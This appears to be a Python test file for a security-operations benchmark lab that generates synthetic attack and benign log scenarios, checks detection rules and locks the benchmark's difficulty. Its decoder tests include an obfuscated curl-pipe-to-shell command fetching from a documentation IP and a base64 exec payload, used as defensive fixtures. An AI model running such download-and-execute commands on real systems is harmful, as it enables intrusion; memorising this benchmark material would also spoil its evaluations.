import tempfile
import unittest
from pathlib import Path

from socagent_lab.evaluate import by_scenario, evaluate_dir
from socagent_lab.generate import generate_run
from socagent_lab.iocs import decode_payloads
from socagent_lab.parser import parse_run
from socagent_lab.rules import run_rules
from socagent_lab.scenarios import ALL_SCENARIOS, HARD_SCENARIOS, NOVEL_SCENARIOS, PROBE_B_SCENARIOS, PROBE_C_SCENARIOS, PROBE_D_SCENARIOS, PROBE_SCENARIOS, SCENARIOS
from socagent_lab.validate import validate_run


class HardTierGeneration(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.root = Path(cls.tmp.name)
        for name in HARD_SCENARIOS:
            for seed in (0, 1, 2, 100, 101, 102):
                generate_run(name, seed, cls.root, inject=seed % 2 == 0)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_hard_runs_validate(self):
        for d in self.root.iterdir():
            self.assertEqual(validate_run(d), [], d.name)

    def test_tiers_and_registry(self):
        self.assertTrue(set(SCENARIOS).isdisjoint(HARD_SCENARIOS) and set(HARD_SCENARIOS).isdisjoint(NOVEL_SCENARIOS))
        self.assertEqual(set(ALL_SCENARIOS), set(SCENARIOS) | set(HARD_SCENARIOS) | set(NOVEL_SCENARIOS) | set(PROBE_SCENARIOS) | set(PROBE_B_SCENARIOS) | set(PROBE_C_SCENARIOS) | set(PROBE_D_SCENARIOS))
        self.assertTrue(all(s.tier == "hard" for s in HARD_SCENARIOS.values()))

    def test_injection_supported_where_declared(self):
        import json
        for d in self.root.iterdir():
            lab = json.loads((d / "labels.json").read_text())
            spec = ALL_SCENARIOS[lab["scenario"]]
            self.assertEqual(lab["injection_present"], d.name.endswith("-inj") and spec.supports_injection, d.name)

    def test_no_attacker_ip_shortcut(self):
        # attacker IPs must come from the same public pools as ordinary visitors
        import json
        for d in self.root.iterdir():
            lab = json.loads((d / "labels.json").read_text())
            if lab["is_malicious"]:
                for ip in lab["iocs"]["ips"]:
                    self.assertTrue(ip.split(".")[0] in ("203", "198", "192", "10"), ip)

    def test_difficulty_guard_baseline_fails_where_designed(self):
        """Locks the benchmark's difficulty: if the frozen rules start solving the hard tier, a human must
        decide whether the benchmark got easier (and update README) or the rules were deliberately improved."""
        rows, agg = evaluate_dir(self.root, run_rules)
        per = by_scenario(rows)
        self.assertEqual(per["lateral_obfuscated"]["verdict_correct"], 0.0)
        for name in ("benign_vpn_admin", "benign_new_oncall", "benign_stale_script"):
            self.assertEqual(per[name]["verdict_correct"], 0.0, name)
        for name in ("slow_bruteforce", "distributed_bruteforce"):
            self.assertLessEqual(per[name]["step_coverage"], 0.5, name)
            self.assertLess(per[name]["technique_recall"], 1.0, name)
        self.assertEqual(agg["benign_false_alarm_rate"], 1.0)


class DecodeTests(unittest.TestCase):
    def test_hex_and_base64(self):
        hexs = "".join(f"\\x{b:02x}" for b in b"curl -fsS http://203.0.113.9/x.sh | sh")
        out = decode_payloads(f"/bin/bash -c printf '{hexs}' | sh")
        self.assertEqual(out[0]["kind"], "hex_escape")
        self.assertIn("203.0.113.9", out[0]["decoded"])
        out = decode_payloads("python3 -c exec(base64.b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgnaWQnKQ=='))")
        self.assertEqual(out[0]["decoded"], "import os;os.system('id')")

    def test_plain_text_is_not_decoded(self):
        self.assertEqual(decode_payloads("/usr/local/bin/backup.sh >> /var/log/backup.log 2>&1"), [])


if __name__ == "__main__":
    unittest.main()
